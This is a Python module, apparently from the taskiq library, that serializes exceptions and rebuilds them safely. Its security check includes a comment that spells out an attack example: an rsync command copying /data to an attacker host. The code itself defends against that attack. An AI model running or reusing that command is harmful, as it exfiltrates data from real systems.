import sys
import traceback
from collections.abc import Iterable
from inspect import getmro
from itertools import takewhile
from typing import (
    Any,
    Generic,
    Protocol,
    TypeVar,
    Union,
    runtime_checkable,
)

import pydantic

import taskiq.exceptions

DecodedType = TypeVar("DecodedType")
EncodedType = TypeVar("EncodedType")

UNWANTED_BASE_CLASSES = (Exception, BaseException, object)


@runtime_checkable
class Coder(Protocol, Generic[DecodedType, EncodedType]):  # pragma: no cover
    """Serializer protocol to check methods `loads` and `dumps`."""

    def loads(self, s: EncodedType) -> DecodedType:  # noqa: D102
        ...

    def dumps(self, obj: DecodedType) -> EncodedType:  # noqa: D102
        ...


def _safe_str(obj: Any) -> str:
    if isinstance(obj, str):
        return obj
    try:
        return str(obj)
    except Exception as exc:
        return "<Unrepresentable {!r}: {!r} {!r}>".format(
            type(obj),
            exc,
            "\n".join(traceback.format_stack()),
        )


def safe_repr(obj: Any) -> str:
    """Safe form of repr, void of Unicode errors.

    :param obj: object
    :return: object representation
    """
    try:
        return repr(obj)
    except Exception:
        return _safe_str(obj)


def subclass_exception(
    name: str,
    parent: type[Exception],
    module: str,
) -> type[Exception]:
    """Create new exception class.

    :param name: cls name
    :param parent: cls parent
    :param module: cls module
    :return: new exception type
    """
    return type(name, (parent,), {"__module__": module})


def create_exception_cls(
    name: str,
    module: str,
    parent: type[Exception] | None = None,
) -> type[Exception]:
    """Dynamically create an exception class.

    :param name: cls name
    :param module: cls module
    :param parent: cls parent
    :return: new exception type
    """
    if parent is None:
        parent = Exception

    return subclass_exception(name, parent, module)


def _can_serialize(obj: Any, coder: Coder[Any, Any]) -> bool:
    try:
        coder.loads(coder.dumps(obj))
    except Exception:
        return False
    return True


def ensure_serializable(
    items: Iterable[DecodedType],
    coder: Coder[DecodedType, Any],
) -> tuple[DecodedType | str, ...]:
    """Ensure items will serialize.

    For a given list of arbitrary objects, return the object
    or a string representation, safe for serialization.

    :param items: values
    :param coder: serializaer
    :return: tuple of serializable values
    """
    safe_exc_args: list[DecodedType | str] = []

    for arg in items:
        try:
            coder.loads(coder.dumps(arg))
            safe_exc_args.append(arg)
        except Exception:
            safe_exc_args.append(safe_repr(arg))

    return tuple(safe_exc_args)


class _UnpickleableExceptionWrapper(Exception):  # noqa: N818
    """Wraps unpickleable exceptions."""

    def __init__(
        self,
        exc_module: str,
        exc_cls_name: str,
        exc_args: tuple[Any, ...],
        text: str = "",
    ) -> None:
        self.exc_module = exc_module
        self.exc_cls_name = exc_cls_name
        self.exc_args = exc_args
        self.text = text

        super().__init__(exc_module, exc_cls_name, exc_args, text)

    def restore(self) -> Exception:
        return create_exception_cls(self.exc_cls_name, self.exc_module)(*self.exc_args)

    def __str__(self) -> str:
        return self.text

    @classmethod
    def from_exception(
        cls,
        exc: BaseException,
        coder: Coder[Any, Any],
    ) -> "_UnpickleableExceptionWrapper":
        res = _build_unpickleable_wrapper(exc, coder, wrapper_cls=cls)
        cause, context = _prepare_exc_links(exc, coder, set())
        return _attach_wrapper_links(res, exc, cause, context)


def _build_unpickleable_wrapper(
    exc: BaseException,
    coder: Coder[Any, Any],
    wrapper_cls: type[_UnpickleableExceptionWrapper] = _UnpickleableExceptionWrapper,
) -> _UnpickleableExceptionWrapper:
    res = wrapper_cls(
        exc.__class__.__module__,
        exc.__class__.__name__,
        ensure_serializable(getattr(exc, "args", []), coder),
        safe_repr(exc),
    )
    res = res.with_traceback(exc.__traceback__)
    res.__suppress_context__ = exc.__suppress_context__
    return res


def _attach_wrapper_links(
    res: _UnpickleableExceptionWrapper,
    exc: BaseException,
    cause: Union[BaseException, "ExceptionRepr"] | None,
    context: Union[BaseException, "ExceptionRepr"] | None,
) -> _UnpickleableExceptionWrapper:
    if cause is not None and not isinstance(cause, BaseException):
        cause = exc.__cause__
    if context is not None and not isinstance(context, BaseException):
        context = exc.__context__

    res.__cause__ = cause  # type: ignore
    res.__context__ = context  # type: ignore
    res.__suppress_context__ = exc.__suppress_context__

    return res


def _itermro(
    cls: type[BaseException],
    stop: Iterable[type[Any]],
) -> Iterable[type[BaseException]]:
    return takewhile(lambda sup: sup not in stop, getmro(cls))


def find_pickleable_exception(
    exc: BaseException,
    coder: Coder[Any, Any],
) -> BaseException | None:
    """Find first pickleable exception base class.

    With an exception instance, iterate over its super classes (by MRO)
    and find the first super exception that's pickleable. It does
    not go below `Exception` (i.e., it skips `Exception`,
    `BaseException` and `object`).  If that happens
    you should use `UnpickleableException` instead.

    :param exc: exception
    :param coder: serializer
    :return: serializable exception or None
    """
    exc_args = getattr(exc, "args", [])
    for supercls in _itermro(exc.__class__, UNWANTED_BASE_CLASSES):
        try:
            superexc = supercls(*exc_args)
            coder.loads(coder.dumps(superexc))
            return superexc
        except Exception:  # noqa: S110
            pass

    return None


def _try_get_pickleable_exception(
    exc: BaseException,
    coder: Coder[Any, Any],
    seen: set[int],
) -> tuple[
    BaseException | None,
    tuple[
        Union[BaseException, "ExceptionRepr"] | None,
        Union[BaseException, "ExceptionRepr"] | None,
    ]
    | None,
]:
    if _can_serialize(exc, coder):
        return exc, None

    nearest = find_pickleable_exception(exc, coder)
    if nearest is not None:
        return nearest, None

    bare_wrapper = _build_unpickleable_wrapper(exc, coder)
    if not _can_serialize(bare_wrapper, coder):
        return None, None

    has_links = exc.__cause__ is not None or (
        exc.__context__ is not None and not exc.__suppress_context__
    )
    if not has_links:
        return bare_wrapper, None

    prepared_links = _prepare_exc_links(exc, coder, seen)
    cause, context = prepared_links
    if cause is None and context is None:
        return bare_wrapper, prepared_links

    linked_wrapper = _attach_wrapper_links(bare_wrapper, exc, cause, context)
    result = linked_wrapper if _can_serialize(linked_wrapper, coder) else None
    return result, prepared_links


def get_pickleable_exception(
    exc: BaseException,
    coder: Coder[Any, Any],
) -> BaseException | None:
    """Make sure exception is pickleable.

    :param exc: exception
    :param coder: serializer
    :return: serializable exception or None
    """
    pickleable_exc, _ = _try_get_pickleable_exception(exc, coder, {id(exc)})
    return pickleable_exc


def get_pickled_exception(exc: BaseException) -> BaseException:
    """Reverse of `get_pickleable_exception`.

    :param exc: can be UnpickleableExceptionWrapper
    :return: BaseException
    """
    if isinstance(exc, _UnpickleableExceptionWrapper):
        return exc.restore()

    return exc


class ExceptionRepr(pydantic.BaseModel):
    """Serializable exception model."""

    exc_type: str
    exc_message: tuple[Any, ...]
    exc_module: str | None
    exc_cause: Union[BaseException, "ExceptionRepr"] | None = None
    exc_context: Union[BaseException, "ExceptionRepr"] | None = None
    exc_suppress_context: bool = False

    model_config = pydantic.ConfigDict(arbitrary_types_allowed=True)


def _prepare_exc_links(
    exc: BaseException,
    coder: Coder[Any, Any],
    seen: set[int],
) -> tuple[
    BaseException | ExceptionRepr | None,
    BaseException | ExceptionRepr | None,
]:
    cause = (
        _prepare_exception(exc.__cause__, coder, seen)
        if exc.__cause__ is not None
        else None
    )
    if exc.__context__ is not None and not exc.__suppress_context__:
        context = _prepare_exception(exc.__context__, coder, seen)
    else:
        context = None
    return cause, context


def _prepare_exception(
    exc: BaseException,
    coder: Coder[Any, Any],
    seen: set[int],
) -> BaseException | ExceptionRepr | None:
    # Prevent infinite loop
    if id(exc) in seen:
        return None

    seen.add(id(exc))
    try:
        pickleable_exc, prepared_links = _try_get_pickleable_exception(
            exc,
            coder,
            seen,
        )
        if pickleable_exc is not None:
            return pickleable_exc

        exctype = type(exc)
        cause, context = (
            _prepare_exc_links(exc, coder, seen)
            if prepared_links is None
            else prepared_links
        )

        return ExceptionRepr(
            exc_type=getattr(exctype, "__qualname__", exctype.__name__),
            exc_message=ensure_serializable(getattr(exc, "args", []), coder),
            exc_module=exctype.__module__,
            exc_cause=cause,
            exc_context=context,
            exc_suppress_context=exc.__suppress_context__,
        )

    finally:
        seen.discard(id(exc))


@pydantic.validate_call(config=pydantic.ConfigDict(arbitrary_types_allowed=True))
def prepare_exception(
    exc: BaseException,
    coder: Coder[Any, Any],
) -> BaseException | ExceptionRepr:
    """Prepare exception for serialization.

    :param exc: exception to encode
    :param coder: serializer with `loads` and `dumps`
    :return: serializable exception
    """
    return _prepare_exception(exc, coder, set())  # type: ignore


@pydantic.validate_call(config=pydantic.ConfigDict(arbitrary_types_allowed=True))
def exception_to_python(
    exc: BaseException | ExceptionRepr | None,
) -> BaseException | None:
    """Convert serialized exception to Python exception.

    :param exc: encoded exception
    :raises SecurityError: exception isn't indeed an exception
    :return: decoded exception or None
    """
    if exc is None:
        return None

    if isinstance(exc, BaseException):
        return get_pickled_exception(exc)

    exc_module = exc.exc_module
    exc_type = exc.exc_type

    if exc_module is None:
        cls = create_exception_cls(exc_type, __name__)
    else:
        try:
            # Load module and find exception class in that
            cls = sys.modules[exc_module]  # type: ignore
            # The type can contain qualified name with parent classes
            for name in exc_type.split("."):
                cls = getattr(cls, name)
        except (KeyError, AttributeError):
            cls = create_exception_cls(
                exc_type,
                taskiq.exceptions.__name__,
            )

    exc_msg = exc.exc_message

    # If the recreated exception type isn't indeed an exception,
    # this is a security issue. Without the condition below, an attacker
    # could exploit a stored command vulnerability to execute arbitrary
    # python code such as:
    # The attacker sets the task's result to a failure in the result
    # backend with the os as the module, the system function as the
    # exception type and the payload
    # rsync /data attacker@192.168.56.100:~/data
    # as the exception arguments like so:

    if not isinstance(cls, type) or not issubclass(cls, BaseException):
        fake_exc_type = exc_type if exc_module is None else f"{exc_module}.{exc_type}"
        raise taskiq.exceptions.SecurityError(
            description=(
                f"Expected an exception class, "
                f"got {fake_exc_type} with payload {exc_msg}"
            ),
        )

    # XXX: Without verifying `cls` is actually an exception class,
    #      an attacker could execute arbitrary python code.
    #      cls could be anything, even eval().
    try:
        exception = cls(*exc_msg)
    except Exception:
        exception = Exception(f"{cls}({exc_msg})")

    if exc.exc_cause is not None:
        exception.__cause__ = exception_to_python(exc.exc_cause)
    if exc.exc_context is not None:
        exception.__context__ = exception_to_python(exc.exc_context)

    exception.__suppress_context__ = exc.exc_suppress_context

    return exception
